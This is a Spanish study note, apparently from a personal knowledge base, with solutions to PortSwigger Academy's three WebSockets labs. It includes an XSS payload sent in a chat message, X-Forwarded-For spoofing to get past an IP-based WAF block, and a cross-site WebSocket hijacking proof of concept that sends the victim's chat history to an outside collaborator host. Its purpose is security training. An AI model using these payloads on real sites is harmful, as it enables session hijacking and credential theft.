---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/websockets"
formato: curso
leido: 
aliases:
  - PortSwigger WebSockets
tags:
  - dominio/web
---

# @portswigger-websockets-labs

## De qué va

Academy de PortSwigger, módulo **WebSockets**. Tres labs: manipular mensajes, manipular el handshake, y cross-site WebSocket hijacking. Ejes en [[MOC - WebSocket]].

## Progresión del módulo

Inyectar en el mensaje → manipular el handshake (y evadir filtro con XFF) → CSWSH (handshake sin token).

## Labs

### Manipulating WebSocket messages to exploit vulnerabilities

> [!example]- Solución
> **Aísla:** inyección en el canal → [[WebSocket - inyección en mensajes]]
>
> 1. El chat de soporte manda JSON por WebSocket (`{"message":"..."}`). Lo que escribo se guarda y se muestra al agente de soporte sin sanear.
> 2. Intercepto el mensaje WS con Burp (pestaña WebSockets) y reemplazo el texto por un payload XSS.
> 3. **Payload:** `<img src=1 onerror='alert(1)'>`.
> 4. **Confirma:** el agente que lee el chat ejecuta el XSS (lab resuelto).

^inyeccion-mensaje

### Manipulating the WebSocket handshake to exploit vulnerabilities

> [!example]- Solución
> **Aísla:** manipular handshake → [[WebSocket - inyección en mensajes]]
>
> 1. El mismo XSS ahora lo filtra un WAF; al dispararlo, bloquea por **IP**.
> 2. El bloqueo se resetea reconectando con otra IP aparente: reabro el **handshake** agregando `X-Forwarded-For`.
> 3. En Burp: "Reconnect" el WebSocket, agrego `X-Forwarded-For: 1.1.1.1` al handshake, y reenvío el mensaje — ahora con el payload ofuscado para esquivar el filtro de contenido.
> 4. **Confirma:** el XSS pasa y se ejecuta sobre el soporte.

^handshake

### Cross-site WebSocket hijacking

> [!example]- Solución
> **Aísla:** CSWSH → [[WebSocket - cross-site hijacking]]
>
> 1. El handshake WS se autentica solo por **cookie** y **no** valida `Origin` ni lleva token CSRF: cualquier sitio puede abrir el WS con las credenciales de la víctima.
> 2. En el exploit server armo JS que abre un WebSocket a la víctima, manda `READY` para pedir el historial de chat, y exfiltra cada mensaje recibido a Collaborator.
> 3. **PoC:**
>    ```js
>    var ws = new WebSocket('wss://TARGET/chat');
>    ws.onopen = () => ws.send('READY');
>    ws.onmessage = e => fetch('https://COLLAB/?m='+encodeURIComponent(e.data));
>    ```
> 4. **Confirma:** el historial de chat de la víctima (con sus credenciales) llega a Collaborator; ahí están sus datos de login.

^cswsh

## Qué me llevo

- [ ] Validar → [[WebSocket - inyección en mensajes]] · [[WebSocket - cross-site hijacking]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Hueco azul: el canal WS no lo inspecciona ninguna fuente (documentado en [[MOC - WebSocket]])

## Notas

Alta confianza en los tres. CSWSH es `CWE-1385` (falta de validación de Origin en WS).
